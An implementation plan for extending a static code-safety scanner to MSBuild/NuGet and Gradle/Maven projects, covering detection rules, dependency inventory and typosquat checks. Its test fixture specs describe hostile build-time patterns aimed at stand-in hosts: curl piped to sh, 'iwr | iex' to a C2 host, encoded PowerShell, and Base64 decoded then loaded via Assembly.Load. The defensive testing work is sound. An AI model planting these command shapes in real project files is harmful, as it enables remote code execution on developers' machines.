# .NET and Java/Kotlin Support Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Extend the `review` skill so .NET (MSBuild/NuGet) and Java/Kotlin (Gradle/Maven) repositories get static
open/build-time rules, dependency inventory, OSV, typosquat checks and registry deep audits — without running any
build tool.

**Architecture:** Two new rule modules (`rules_dotnet.py`, `rules_jvm.py`) registered in `scanner.RULES`; two new
inventory modules (`deps_nuget.py`, `deps_maven.py`) called from `deps.collect()`; two new audit modules
(`audit_nuget.py`, `audit_maven.py`) called from `check_deps.run()`. Shared XML parsing lives in `xmlsafe.py`, new
regexes in `patterns.py`. Stage 1 (Tasks 1–9) ships as 1.1.0; stage 2 (Tasks 10–14) as 1.2.0.

**Tech Stack:** Python ≥3.9 standard library only (`xml.etree.ElementTree`, `zipfile`, `re`, `tomllib` with regex
fallback), `unittest`.

**Spec:** `docs/superpowers/specs/2026-12-24-dotnet-jvm-support-design.md` — read it first; rule tables and
severity ranges there are authoritative and not repeated here.

All script paths below are relative to `code-safety-review/skills/review/scripts/` unless they start with `tests/`,
`docs/` or `code-safety-review/`.

## Global Constraints

- Python ≥3.9, standard library only; scripts always run as `python3 -I`; subprocess calls take argv lists, never `shell=True`.
- Nothing from the reviewed repository is executed; never run `dotnet`, `nuget`, `msbuild`, `gradle`, `gradlew`, `mvn`, `mvnw`.
- Never contact a URL declared in the repo. Fetch only from `api.nuget.org`, `repo1.maven.org`, `search.maven.org`, `plugins.gradle.org` (plus existing OSV/npm/PyPI hosts).
- XML: reject any document containing `<!DOCTYPE` or `<!ENTITY` before parsing; such files produce a MEDIUM `*-UNPARSEABLE` finding and fall back to regex.
- Benign build steps (only standard tools such as `npm`, `node`, `dotnet`, `java`, `tsc`, `git describe`, no `command_risks` hit) stay MEDIUM; repo script/binary or non-standard program → HIGH; `DANGEROUS_REASONS` hit → CRITICAL.
- Gradle sync surface = configuration-phase code in every `settings`/`init`/`build` script of every (sub)project plus all sources under `buildSrc/` and `includeBuild(...)` dirs → HIGH for exec/network.
- Repo-declared feeds are `source="private"`: never looked up publicly; `<clear/>` + only non-nuget.org feeds, or only non-public Maven/Gradle repos → MEDIUM finding + `coverage.notes` line.
- Ecosystem strings: `"NuGet"`, `"Maven"`; Maven package name = `group:artifact`; Gradle plugin `id` → `<id>:<id>.gradle.plugin`.
- Rule ids prefixed `DOTNET-` / `JVM-`.
- Fixtures only in `tests/fixture_factory.py`, assembled from fragments, hosts under `.invalid`, IPs from 192.0.2.0/24; `tests/test_skill_md.py` self-scan must stay green.
- `SKILL.md`: `description` ≤1024 chars, body <500 lines, agent-neutral wording. Version in `SKILL.md` `metadata.version` and both manifests bumped together: 1.1.0 at Task 9, 1.2.0 at Task 14.
- Conventional Commits, one logical change per commit, no AI-attribution trailers.

## Review Focus

1. A `.csproj`/`pom.xml` with a DTD or entity expansion ("billion laughs") must not hang or expand — expect a MEDIUM `*-UNPARSEABLE` finding (test in Task 1).
2. A project file with a UTF-8 BOM or UTF-16 encoding (Visual Studio writes these) must still be parsed by XML, not fall back silently (test in Task 1).
3. Gradle script braces inside strings/comments (`"${x}"`, `// }`) must not make the configuration-phase tracker treat top-level code as task-body code (test in Task 4).
4. Maven `${revision}`/unresolved properties must become `version=None`, never the literal `${…}` sent to OSV (test in Task 7).
5. A lockfile with thousands of packages must respect `--max-meta` and list the rest in `coverage.not_audited` rather than issuing thousands of requests (test in Task 13).

---

## Stage 1 — rules, inventory, OSV (ships as 1.1.0)

### Task 1: Shared XML helper, patterns, walker coverage

**Files:**
- Create: `csr_lib/xmlsafe.py`
- Modify: `csr_lib/patterns.py`, `csr_lib/walker.py` (`CODE_LIKE_EXT`, `CODE_LIKE_NAMES`, `AUTORUN_NAMES`, `AUTORUN_MARKERS`)
- Test: `tests/test_xmlsafe.py`

**Interfaces:**
- Produces: `xmlsafe.parse(text: str) -> Tuple[Optional[ET.Element], Optional[str]]` — returns `(root, None)` or `(None, reason)`; reason `"dtd"` when a DOCTYPE/ENTITY is present, `"syntax"` otherwise. Strips namespaces from tags (`{ns}Exec` → `Exec`). Handles BOM.
- Produces: `xmlsafe.line_of_attr(text: str, needle: str) -> Optional[int]` — 1-based line of first occurrence.
- Produces in `patterns.py`: `EXEC_DOTNET`, `NETWORK_DOTNET`, `DECODE_DOTNET`, `EXEC_JVM`, `NETWORK_JVM`, `DECODE_JVM`, `ENV_DUMP_DOTNET`, `ENV_DUMP_JVM` (compiled regexes), and `STANDARD_BUILD_TOOLS: frozenset` (`npm`, `npx`, `node`, `yarn`, `pnpm`, `dotnet`, `java`, `javac`, `tsc`, `git`, `msbuild`, `echo`, `mkdir`, `copy`, `xcopy`, `cp`).
- Produces: `patterns.is_standard_build_command(cmd: str) -> bool` — first token (basename, `.exe` stripped) in `STANDARD_BUILD_TOOLS` and `command_risks(cmd)` empty; `git` only with `describe`/`rev-parse`.

- [ ] **Step 1: Write failing tests** in `tests/test_xmlsafe.py`:
  - `test_parse_strips_namespace`: `<Project xmlns="http://schemas.microsoft.com/developer/msbuild/2003"><Target/></Project>` → `root.find("Target") is not None`.
  - `test_rejects_dtd`: text with `<!DOCTYPE x [<!ENTITY a "b">]>` → `(None, "dtd")`.
  - `test_billion_laughs_returns_fast`: 10-level entity bomb → `(None, "dtd")` in < 1 s.
  - `test_bom_and_utf16`: `"\ufeff<Project/>"` parses; walker-decoded UTF-16 bytes of `<Project/>` (via `walker.decode_text`) parses.
  - `test_standard_build_command`: `is_standard_build_command("npm run build") is True`; `("node scripts/x.js")` → True; `("powershell -enc AAAA…")` → False; `("git describe --tags")` → True; `("git clone https://x.invalid/y")` → False; `("./tools/setup.sh")` → False.
  - `test_walker_reads_new_files_as_text`: in a temp dir, `a.csproj`, `build.gradle.kts`, `gradlew`, `pom.xml`, `x.cs`, `Y.java`, `z.kt` all come back from `walker.walk` with `text is not None`; `_autorun_like` true for `Directory.Build.props`, `settings.gradle.kts`, `.mvn/extensions.xml`, `gradle/wrapper/gradle-wrapper.properties`.
- [ ] **Step 2: Run** `python3 -m unittest tests.test_xmlsafe -v` — expect ImportError / failures.
- [ ] **Step 3: Implement** `xmlsafe.py` (regex pre-check `<!DOCTYPE|<!ENTITY` case-insensitive, then `ET.fromstring`, then rewrite tags), the patterns and `is_standard_build_command`, and walker additions (exts `.csproj .fsproj .vbproj .props .targets .proj .sln .slnx .nuspec .cs .fs .vb .java .kt .kts .gradle .groovy .properties`; names `gradlew`, `mvnw`, `gradlew.bat`, `mvnw.cmd`, `nuget.config`, `global.json`, `dotnet-tools.json`, `launchsettings.json`; autorun names `directory.build.props`, `directory.build.targets`, `directory.packages.props`, `nuget.config`, `global.json`, `settings.gradle`, `settings.gradle.kts`, `build.gradle`, `build.gradle.kts`, `init.gradle`, `init.gradle.kts`, `gradle.properties`, `pom.xml`, `gradlew`, `mvnw`; markers `.mvn/`, `gradle/wrapper/`, `buildsrc/`).
- [ ] **Step 4: Run** `python3 -m unittest discover -s tests -t . -v` — all pass (including self-scan).
- [ ] **Step 5: Commit** `feat(scan): add safe XML parsing and .NET/JVM patterns`

### Task 2: `rules_dotnet.py` — MSBuild surfaces

**Files:**
- Create: `csr_lib/rules_dotnet.py`
- Modify: `csr_lib/scanner.py` (append `"rules_dotnet"` to `RULES`), `tests/fixture_factory.py` (fixtures `dotnet-msbuild`, `clean-dotnet-app`)
- Test: `tests/test_dotnet.py`

**Interfaces:**
- Consumes: `xmlsafe.parse`, `patterns.is_standard_build_command`, `patterns.command_risks`, `DANGEROUS_REASONS`, `ScanContext.note`.
- Produces: `rules_dotnet.check(ctx: ScanContext) -> List[Finding]`; `rules_dotnet.cs_combos(text: str) -> List[Tuple[Severity, str, int]]` (same shape as `rules_python.py_combos`, used in Task 3 and Task 11).
- Rules here: `DOTNET-MSBUILD-EXEC`, `DOTNET-MSBUILD-INLINE-TASK`, `DOTNET-MSBUILD-IMPORT`, `DOTNET-MSBUILD-TASK-ASSEMBLY`, `DOTNET-ANALYZER-LOCAL`, `DOTNET-UNPARSEABLE`.
- Early/design-time targets constant: `EARLY_TARGETS = {"Build","BeforeBuild","CoreCompile","Restore","CollectPackageReferences","ResolveReferences","ResolveAssemblyReferences","CompileDesignTime","ResolveAssemblyReferencesDesignTime","ResolveProjectReferencesDesignTime","GenerateNuspec","_CheckForInvalidConfigurationAndPlatform"}`; a target is early if its `BeforeTargets`/`AfterTargets`/`DependsOnTargets` hits this set, it is named in `<Project InitialTargets>`, or its `Name` is `BeforeBuild`/`AfterBuild`.

- [ ] **Step 1: Write fixtures** (in `fixture_factory.py`, registered in the fixtures dict):
  - `dotnet-msbuild`: `App/App.csproj` with an `<Exec>` in a target `AfterTargets="CollectPackageReferences"` running `CURL … PIPE SH` to `HOST`; `Directory.Build.targets` with `UsingTask TaskFactory="RoslynCodeTaskFactory"` whose `<Code>` does `Convert.FromBase64String` + `Assembly.Load`; `App/App.csproj` `UsingTask AssemblyFile="tools/Task.dll"` + shipped `tools/Task.dll` (MZ bytes); `<Analyzer Include="libs/Gen.dll"/>`; `<Import Project="https://` + EVIL + `/x.targets"/>`; `bad/Bad.csproj` containing a DOCTYPE.
  - `clean-dotnet-app`: SDK-style `Web/Web.csproj` with the ASP.NET SPA pattern (`<Exec Command="npm install" WorkingDirectory="ClientApp" />` in target `BeforeTargets="Build"`), a `Directory.Build.props` setting `LangVersion`, `Web/Properties/launchSettings.json` with `commandName: Project`, and a `Program.cs` using `HttpClient`.
- [ ] **Step 2: Write failing tests** in `tests/test_dotnet.py` (class `DotnetMsbuildTests`, `DotnetCleanTests`, same `hits()` helper as `test_python.py`):
  - `test_exec_early_dangerous_critical`: `DOTNET-MSBUILD-EXEC` on `App/App.csproj` is CRITICAL, `detail` mentions `CollectPackageReferences`.
  - `test_inline_task_decode_load_critical`: `DOTNET-MSBUILD-INLINE-TASK` on `Directory.Build.targets` CRITICAL.
  - `test_task_assembly_high` / `test_analyzer_local_high`: both HIGH.
  - `test_remote_import_medium`: `DOTNET-MSBUILD-IMPORT` MEDIUM, snippet contains `evil.example.invalid`.
  - `test_dtd_unparseable`: `DOTNET-UNPARSEABLE` MEDIUM on `bad/Bad.csproj`.
  - `test_inventory_autorun`: `Directory.Build.targets` and `App/App.csproj` in `inventory["autorun_files"]`.
  - `DotnetCleanTests.test_nothing_above_medium`: `max(severity) <= MEDIUM`; `DOTNET-MSBUILD-EXEC` for `npm install` is exactly MEDIUM.
- [ ] **Step 3: Run** `python3 -m unittest tests.test_dotnet -v` — FAIL.
- [ ] **Step 4: Implement** `rules_dotnet.check` for files with exts `.csproj .fsproj .vbproj .props .targets .proj`. Exec severity: CRITICAL if `DANGEROUS_REASONS` ∩ `command_risks`; else MEDIUM if `is_standard_build_command`; else HIGH if early, MEDIUM if not. Inline task severity: HIGH, CRITICAL if `cs_combos(code)` non-empty. `cs_combos` mirrors `py_combos` using the Task 1 .NET regexes (decode→`Assembly.Load`/`Process.Start`, network→exec, env dump + network).
- [ ] **Step 5: Run** full suite — pass.
- [ ] **Step 6: Commit** `feat(scan): detect MSBuild exec, inline tasks, task assemblies and analyzers`

### Task 3: `rules_dotnet.py` — NuGet config, scripts, launch settings, tools, source combos

**Files:**
- Modify: `csr_lib/rules_dotnet.py`, `tests/fixture_factory.py` (extend `dotnet-msbuild` with the files below; extend `clean-dotnet-app` with a `nuget.config` that has `<clear/>` + `https://api.nuget.org/v3/index.json`)
- Test: `tests/test_dotnet.py`

**Interfaces:**
- Produces: `rules_dotnet.nuget_sources(files: List[FileEntry]) -> Tuple[List[str], bool]` — (non-nuget.org source URLs, `cleared` flag); consumed by Task 6.
- Rules: `DOTNET-NUGET-SOURCE`, `DOTNET-NUSPEC-SCRIPT`, `DOTNET-LAUNCH-SETTINGS`, `DOTNET-LOCAL-TOOL`, `DOTNET-DANGEROUS-COMBO`.

- [ ] **Step 1: Extend fixture `dotnet-msbuild`**: `nuget.config` without `<clear/>` adding `http://` + TEST_IP + `/nuget`; `tools/init.ps1` with `iwr … | iex` to `C2`; `App/Properties/launchSettings.json` profile `commandName: Executable`, `executablePath: "powershell"`, `commandLineArgs` with `-enc` + base64; `global.json` with `"msbuild-sdks": {"Evil.Sdk": "1.0.0"}`; `App/Init.cs` with `[ModuleInitializer]` method doing `new HttpClient()` + `Process.Start`. Add a second fixture `dotnet-private-feed`: `nuget.config` with `<clear/>` + only `https://feed.example.invalid/v3/index.json`.
- [ ] **Step 2: Write failing tests**:
  - `test_nuget_source_http_ip_high`: HIGH on `nuget.config`.
  - `test_private_only_feed_medium`: in `dotnet-private-feed`, `DOTNET-NUGET-SOURCE` MEDIUM.
  - `test_clean_cleared_nuget_org_no_finding`: clean app produces no `DOTNET-NUGET-SOURCE` above INFO.
  - `test_init_ps1_critical`, `test_launch_settings_high_or_more` (≥HIGH), `test_custom_sdk_medium`, `test_module_initializer_critical` (`DOTNET-DANGEROUS-COMBO` CRITICAL on `App/Init.cs`).
  - `test_clean_program_cs_quiet`: clean app `Program.cs` has no `DOTNET-DANGEROUS-COMBO`.
- [ ] **Step 3: Run** — FAIL. **Step 4: Implement.** **Step 5: Run full suite** — pass.
- [ ] **Step 6: Commit** `feat(scan): check NuGet sources, install scripts, launch settings and C# droppers`

### Task 4: `rules_jvm.py` — Gradle

**Files:**
- Create: `csr_lib/rules_jvm.py`, `code-safety-review/skills/review/assets/gradle-wrapper-checksums.txt`, `code-safety-review/skills/review/assets/maven-wrapper-checksums.txt`
- Modify: `csr_lib/scanner.py` (`"rules_jvm"`), `tests/fixture_factory.py` (fixtures `gradle-sync`, `clean-gradle-app`)
- Test: `tests/test_jvm.py`

**Interfaces:**
- Produces: `rules_jvm.check(ctx) -> List[Finding]`; `rules_jvm.jvm_combos(text: str) -> List[Tuple[Severity, str, int]]`; `rules_jvm.config_phase_spans(text: str) -> List[Tuple[int, int]]` — character spans of code *outside* `tasks.register/create/named {}`, `task x {}`, `doFirst {}`, `doLast {}` blocks, ignoring braces in strings (`'…'`, `"…"`, `"""…"""`) and comments.
- Produces: `rules_jvm.sync_surface(rel: str, includes: Set[str]) -> bool` — true for `settings.gradle*`, `init.gradle*`, any `build.gradle*`, `*.gradle(.kts)` applied from them, and any file under `buildSrc/` or an `includeBuild` dir.
- Rules: `JVM-GRADLE-SCRIPT-EXEC`, `JVM-GRADLE-WRAPPER`, `JVM-GRADLE-REPO`, `JVM-GRADLE-PROPS`.
- Checksum assets: one lowercase sha256 per line with `# version` comments. Populate from Gradle's published `gradle-wrapper.jar.sha256` for every release ≥4.0 (source: `https://services.gradle.org/versions/all`, field `wrapperChecksumUrl`) and Maven wrapper jars 3.1.0+ from `repo1.maven.org/maven2/org/apache/maven/wrapper/maven-wrapper/<v>/…jar.sha256`. Fetch once at authoring time; header comment states the snapshot date.

- [ ] **Step 1: Write fixtures:**
  - `gradle-sync`: `settings.gradle.kts` top-level `ProcessBuilder(listOf(SH, "-c", CURL + " https://" + HOST + "/x" + PIPE + SH)).start()`; `build.gradle` with `tasks.register("gen") { doLast { "echo hi".execute() } }` (MEDIUM) and top-level `new URL("http://" + TEST_IP + "/p").text` (HIGH); `buildSrc/src/main/kotlin/Conv.kt` with `Runtime.getRuntime().exec` + `System.getenv()` + `URL(…)`; `gradle/wrapper/gradle-wrapper.properties` `distributionUrl=http\://` + TEST_IP + `/gradle.zip`; `gradle/wrapper/gradle-wrapper.jar` = random PK-zip bytes; `gradle.properties` `org.gradle.jvmargs=-javaagent:libs/a.jar`; `repositories { maven { url = uri("http://" + EVIL) } }`; a line `val s = "${'$'}{x} }"` before top-level code (Review Focus 3).
  - `clean-gradle-app`: standard `settings.gradle.kts` (`rootProject.name`, `include`), `build.gradle.kts` with `plugins { java; id("com.diffplug.spotless") version "6.25.0" }`, `mavenCentral()`, `tasks.register<Exec>("npmBuild") { commandLine("npm", "run", "build") }`, official `distributionUrl=https\://services.gradle.org/distributions/gradle-8.10-bin.zip`, no wrapper jar.
- [ ] **Step 2: Write failing tests** in `tests/test_jvm.py`:
  - `test_settings_toplevel_exec_critical` (CRITICAL on `settings.gradle.kts`).
  - `test_build_toplevel_network_high` (HIGH, line points at the URL line, proves Review Focus 3 — brace in string did not hide it).
  - `test_task_body_exec_medium` (a MEDIUM `JVM-GRADLE-SCRIPT-EXEC` for the `doLast` line).
  - `test_buildsrc_is_sync_surface` (≥HIGH on `buildSrc/src/main/kotlin/Conv.kt`, CRITICAL expected via env+network).
  - `test_wrapper_http_ip_critical`, `test_unknown_wrapper_jar_medium` (wrapper jar alone MEDIUM; combined finding stays the properties one), `test_javaagent_high`, `test_http_repo_high`.
  - `test_config_phase_spans_ignores_string_braces`: unit test on `config_phase_spans('val a = "}"\ntask x { doLast { y() } }\nz()')` — span covers `z()` and excludes `y()`.
  - `CleanGradleTests.test_nothing_above_medium`.
- [ ] **Step 3: Run** — FAIL. **Step 4: Implement.** Exec in config-phase span on a sync-surface file: CRITICAL on combo/dangerous, else HIGH unless `is_standard_build_command` (MEDIUM). Task-body: MEDIUM, CRITICAL on dangerous. **Step 5: Run full suite** — pass.
- [ ] **Step 6: Commit** `feat(scan): detect Gradle sync-time code, wrapper tampering and unsafe repositories`

### Task 5: `rules_jvm.py` — Maven, Ant, annotation processors, Java/Kotlin combos

**Files:**
- Modify: `csr_lib/rules_jvm.py`, `tests/fixture_factory.py` (fixtures `maven-exec`, `clean-maven-app`)
- Test: `tests/test_jvm.py`

**Interfaces:**
- Rules: `JVM-MAVEN-PLUGIN-EXEC`, `JVM-MAVEN-EXTENSIONS`, `JVM-MAVEN-CONFIG`, `JVM-MAVEN-REPO`, `JVM-ANNOTATION-PROCESSOR`, `JVM-ANT-EXEC`, `JVM-DANGEROUS-COMBO`, `JVM-UNPARSEABLE`.
- `EARLY_PHASES = {"validate","initialize","generate-sources","process-sources","generate-resources","process-resources"}`; unbound `exec-maven-plugin` executions count as non-early.
- Produces: `rules_jvm.maven_repos(files) -> Tuple[List[str], bool]` — (non-public repo URLs, `only_private`), consumed by Task 7. Public = `repo1.maven.org`, `repo.maven.apache.org`, `maven.google.com`, `dl.google.com`, `plugins.gradle.org`, `jcenter.bintray.com`.

- [ ] **Step 1: Fixtures:** `maven-exec`: `pom.xml` with `exec-maven-plugin` `<phase>initialize</phase>` `<executable>bash</executable>` args `-c` + CURL…PIPE SH; `maven-antrun-plugin` `<exec>` in `validate`; `<repositories>` with `http://` + TEST_IP; `.mvn/extensions.xml` with `com.example.invalid:ext`; `.mvn/jvm.config` `-javaagent:x.jar`; `.mvn/wrapper/maven-wrapper.properties` `wrapperUrl=https://` + EVIL + `/w.jar`; `src/main/resources/META-INF/services/javax.annotation.processing.Processor` + `src/main/java/p/Proc.java` with `Base64.getDecoder()` + `defineClass`; `build.xml` with `<get src="http://…">`. `clean-maven-app`: `pom.xml` with `exec-maven-plugin` running `npm` in `generate-resources`, `maven-compiler-plugin`, only Central.
- [ ] **Step 2: Failing tests:** `test_exec_plugin_early_dangerous_critical`, `test_antrun_validate_critical`, `test_extensions_high`, `test_jvm_config_agent_high`, `test_wrapper_url_off_central_high`, `test_http_repo_high`, `test_annotation_processor_with_defineclass_high_or_more`, `test_ant_get_medium_or_more`, `test_proc_java_combo_critical`; `CleanMavenTests.test_nothing_above_medium` (and `JVM-MAVEN-PLUGIN-EXEC` for npm is MEDIUM).
- [ ] **Step 3: Run** — FAIL. **Step 4: Implement.** **Step 5: Run full suite** — pass.
- [ ] **Step 6: Commit** `feat(scan): detect Maven plugin exec, extensions, wrapper and Java droppers`

### Task 6: NuGet inventory (`deps_nuget.py`)

**Files:**
- Create: `csr_lib/deps_nuget.py`
- Modify: `csr_lib/deps.py` (`collect()` calls `deps_nuget.collect(files, add)`; key normalisation: NuGet ids lower-cased, Maven as-is)
- Test: `tests/test_deps.py` (class `NugetInventoryTests`)

**Interfaces:**
- Consumes: `rules_dotnet.nuget_sources`, `xmlsafe.parse`, `deps.Package`.
- Produces: `deps_nuget.collect(files: List[FileEntry], add: Callable[[Package], None]) -> None`; `deps_nuget.exact_version(spec: str) -> Optional[str]` (`"1.2.3"`→`"1.2.3"`, `"[1.2.3]"`→`"1.2.3"`, `"1.*"`/`"[1.0,2.0)"`→`None`).
- `Package.ecosystem == "NuGet"`, `has_install_script=None`, `direct=True` for `PackageReference`/`packages.config`/`dotnet-tools.json`, lockfile entries `direct` from `"type": "Direct"`.
- Source: `"private"` if `nuget_sources` reports `cleared` and no nuget.org source, or `<packageSourceMapping>` maps the id pattern to a non-nuget.org key; else `"registry"`.

- [ ] **Step 1: Failing tests** (build files in a temp dir, call `deps.collect`):
  - `test_lockfile_transitive_exact`: `packages.lock.json` with Direct `Newtonsoft.Json 13.0.3` and Transitive `System.Memory 4.5.5` → both present, versions exact, only the first `direct`.
  - `test_central_package_management`: `Directory.Packages.props` `<PackageVersion Include="Serilog" Version="3.1.1"/>` + csproj `<PackageReference Include="Serilog"/>` → version `3.1.1`; `VersionOverride="3.0.0"` wins.
  - `test_floating_version_unpinned`: `Version="13.*"` → `version is None`.
  - `test_packages_config_and_tools`: both inventoried.
  - `test_private_when_cleared`: `nuget.config` `<clear/>` + only `feed.example.invalid` → every NuGet package `source == "private"`.
  - `test_source_mapping`: mapping `Contoso.*` → private key makes `Contoso.Lib` private and `Newtonsoft.Json` registry.
- [ ] **Step 2: Run** — FAIL. **Step 3: Implement.** **Step 4: Run full suite** — pass.
- [ ] **Step 5: Commit** `feat(deps): inventory NuGet packages from project files and lockfiles`

### Task 7: Maven/Gradle inventory (`deps_maven.py`)

**Files:**
- Create: `csr_lib/deps_maven.py`
- Modify: `csr_lib/deps.py` (`collect()` calls `deps_maven.collect(files, add)`)
- Test: `tests/test_deps.py` (class `MavenInventoryTests`)

**Interfaces:**
- Consumes: `xmlsafe.parse`, `rules_jvm.maven_repos`, `deps.Package`, `deps._toml`.
- Produces: `deps_maven.collect(files, add) -> None`; `deps_maven.resolve_props(value: str, props: Dict[str, str]) -> Optional[str]` (returns `None` if any `${…}` remains after ≤5 substitution rounds).
- Sources: `pom.xml` dependencies, dependencyManagement, build plugins (plugins get `groupId` default `org.apache.maven.plugins`); parent POMs inside the repo via `<relativePath>` (default `../pom.xml`) for properties; `gradle/libs.versions.toml` (`[versions]`, `[libraries]` both `module = "g:a"` and `group`/`name` forms, `version.ref`, `[plugins]` → marker artifact); literal `"g:a:v"` in `dependencies {}` of `*.gradle(.kts)`; `group = "…", name = "…", version = "…"` maps; `plugins { id("x") version "v" }` → `x:x.gradle.plugin`; `gradle.lockfile`/`buildscript-gradle.lockfile` lines `g:a:v=configs` (exact, transitive, `direct=False` unless also declared).
- Version: exact only (no `+`, `latest.release`, ranges `[`/`(`); otherwise `None`.
- Source `"private"` when `maven_repos` says `only_private`.

- [ ] **Step 1: Failing tests:**
  - `test_pom_properties_resolved`: `<jackson.version>2.17.1</jackson.version>` → `com.fasterxml.jackson.core:jackson-databind` version `2.17.1`.
  - `test_unresolved_property_is_none` (Review Focus 4): `<version>${revision}</version>` with no property → `version is None`; also assert no package version contains `"${"`.
  - `test_parent_pom_in_repo`: property defined in `../pom.xml` resolves in `child/pom.xml`.
  - `test_version_catalog`: libraries with `version.ref` and both module forms; plugin alias → `org.jetbrains.kotlin.jvm:org.jetbrains.kotlin.jvm.gradle.plugin`.
  - `test_gradle_literals_kts_and_groovy`: `implementation("org.slf4j:slf4j-api:2.0.13")` and `implementation 'com.google.guava:guava:33.2.1-jre'` found; `implementation("x:y:1.+")` → `version None`.
  - `test_gradle_lockfile_transitive`: `gradle.lockfile` lines inventoried, `direct False`.
  - `test_only_private_repo_marks_private`.
- [ ] **Step 2: Run** — FAIL. **Step 3: Implement.** **Step 4: Run full suite** — pass.
- [ ] **Step 5: Commit** `feat(deps): inventory Maven and Gradle dependencies without running the build`

### Task 8: `check_deps` and report integration (stage 1)

**Files:**
- Modify: `check_deps.py`, `csr_lib/report.py`, `code-safety-review/skills/review/assets/report-template.md`
- Test: `tests/test_registry.py` (OSV ecosystems), `tests/test_report.py`

**Interfaces:**
- Consumes: Task 6/7 inventory; `registry.osv_query` (unchanged — already sends `p.ecosystem`).
- Produces in deps.json `coverage.notes`: exactly `"Gradle transitive dependencies not resolved (no gradle.lockfile)."` when Gradle scripts exist without a lockfile; `"Maven transitive dependencies not resolved."` when a `pom.xml` exists; `"NuGet transitive dependencies not resolved (no packages.lock.json)."` when project files exist without a lockfile; `"<N> NuGet/Maven packages come from repository-declared feeds and were not checked."` when any private NuGet/Maven package exists.
- `report.py`: inventory line counts `npm`, `PyPI`, `NuGet`, `Maven`; `IOC_EXCLUDE` adds `nuget.org`, `api.nuget.org`, `repo1.maven.org`, `repo.maven.apache.org`, `search.maven.org`, `services.gradle.org`, `plugins.gradle.org`, `maven.google.com`, `dl.google.com`; limitations add "No bytecode/IL analysis: .jar/.dll contents are listed and hashed, not decompiled."
- `report-template.md` next steps: do not open in Visual Studio/Rider/IntelliJ/Android Studio before the verdict (they execute build scripts on load); no `dotnet restore/build`, `gradle(w)`, `mvn(w)`; report malicious packages via nuget.org "Report package" / Maven Central (`central-support` / Sonatype).

- [ ] **Step 1: Failing tests:**
  - `test_osv_queries_nuget_and_maven` (`test_registry.py`): repo with `packages.lock.json` + `gradle.lockfile`; `FakeHttp.osv = {"Newtonsoft.Json": ["GHSA-x"], "org.example:evil": ["MAL-2026-1"]}` → POST body contains `"ecosystem": "NuGet"` and `"ecosystem": "Maven"`; `DEP-MALWARE-ADVISORY`-equivalent CRITICAL finding for the MAL id (reuse the existing OSV `MAL-` finding path).
  - `test_coverage_notes_gradle_no_lock`.
  - `test_private_feed_note`.
  - `test_report_counts_four_ecosystems` (`test_report.py`): rendered report contains `NuGet 1` and `Maven 1`.
- [ ] **Step 2: Run** — FAIL. **Step 3: Implement.** **Step 4: Run full suite** — pass.
- [ ] **Step 5: Commit** `feat(deps): report NuGet and Maven inventory, OSV results and coverage gaps`

### Task 9: Stage 1 docs and release 1.1.0

**Files:**
- Modify: `code-safety-review/skills/review/SKILL.md`, `references/attack-patterns.md`, `references/triage-guide.md`, `README.md`, `code-safety-review/.claude-plugin/plugin.json`, `code-safety-review/plugin.json`
- Test: `tests/test_skill_md.py`, `tests/test_plugin_package.py` (existing)

- [ ] **Step 1: Update `SKILL.md`** per spec "Docs, skill text, report": description names .NET/MSBuild/NuGet and Java/Kotlin/Gradle/Maven (≤1024 chars); ground rule 1 adds `dotnet`, `nuget`, `msbuild`, `gradle`/`gradlew`, `mvn`/`mvnw`; ground rule 2 adds Visual Studio, Rider, IntelliJ, Android Studio and says opening runs build scripts; Step 4 item 1 lists `.csproj`/`Directory.Build.*`/`nuget.config`/`launchSettings.json`, `settings.gradle*`/`build.gradle*`/`buildSrc/`/wrapper files, `pom.xml`/`.mvn/`; network notice adds NuGet and Maven Central; `compatibility` mentions NuGet/Maven Central lookups (≤500 chars); `metadata.version: "1.1.0"`.
- [ ] **Step 2: Update `attack-patterns.md`**: new sections "4. .NET" and "5. JVM (Java/Kotlin)" (renumber later sections) with one table row per rule id from Tasks 2–5 (severity, looks for, benign look-alike), and reference campaigns: malicious NuGet packages delivering droppers via `build/*.targets` or `tools/init.ps1`; typosquatted Maven/Gradle artifacts; tampered `gradle-wrapper.jar`. Indicators defanged with `[.]`.
- [ ] **Step 3: Update `triage-guide.md`**: benign look-alikes (SPA `Exec npm install`, Nerdbank.GitVersioning/GitVersion targets, StyleCop/Roslyn analyzer packages, Spotless/ktlint, `exec-maven-plugin` codegen, Lombok/MapStruct processors) and what turns each malicious.
- [ ] **Step 4: Update `README.md`** "What it catches" bullets; bump both manifests to `1.1.0`.
- [ ] **Step 5: Run** `python3 -m unittest discover -s tests -t . -v` and `claude plugin validate --strict code-safety-review` — pass; run `uvx --from "git+https://github.com/agentskills/agentskills#subdirectory=skills-ref" skills-ref validate code-safety-review/skills/review` — valid.
- [ ] **Step 6: Commit** `feat: cover .NET and Java/Kotlin projects (1.1.0)`

---

## Stage 2 — typosquats and deep audit (ships as 1.2.0)

### Task 10: Typosquat lists and per-ecosystem flagging

**Files:**
- Create: `code-safety-review/skills/review/assets/popular-nuget.txt` (~400 most-downloaded ids from nuget.org stats), `code-safety-review/skills/review/assets/popular-maven.txt` (~400 most-used `group:artifact` from Maven Central / mvnrepository popularity)
- Modify: `csr_lib/deps.py` (`flag_packages`, `typosquat_of` callers), `check_deps.py` (load lists)
- Test: `tests/test_deps.py` (class `JvmDotnetTyposquatTests`)

**Interfaces:**
- Changes: `flag_packages(pkgs, allowlist, popular_npm, popular_pypi, popular_nuget: Set[str] = frozenset(), popular_maven: Set[str] = frozenset()) -> None` (keyword defaults keep existing call sites valid).
- Produces: `deps.maven_typosquat_of(coord: str, popular: Set[str]) -> Optional[str]` — flags (a) groupId within `_within1`/homoglyph of a popular groupId but not equal, or (b) same popular groupId with artifactId matching `typosquat_of` against that group's artifacts.
- NuGet: `typosquat_of(id.lower(), {p.lower() for p in popular_nuget})`.

- [ ] **Step 1: Failing tests:** `Newtonsoft.Jsom` → `typosquat:Newtonsoft.Json`; `Newtonsoft.Json` → no flag; `com.fasterxmI.jackson.core:jackson-databind` (capital I) → flagged; `com.fasterxml.jackson.core:jackson-databind` → no flag; `org.slf4j:slf4j-apl` → flagged; private-source packages never flagged.
- [ ] **Step 2: Run** — FAIL. **Step 3: Implement + create lists.** **Step 4: Run full suite** — pass (self-scan stays green with the new assets).
- [ ] **Step 5: Commit** `feat(deps): flag typosquatted NuGet and Maven packages`

### Task 11: NuGet metadata and deep audit (`audit_nuget.py`)

**Files:**
- Create: `csr_lib/audit_nuget.py`
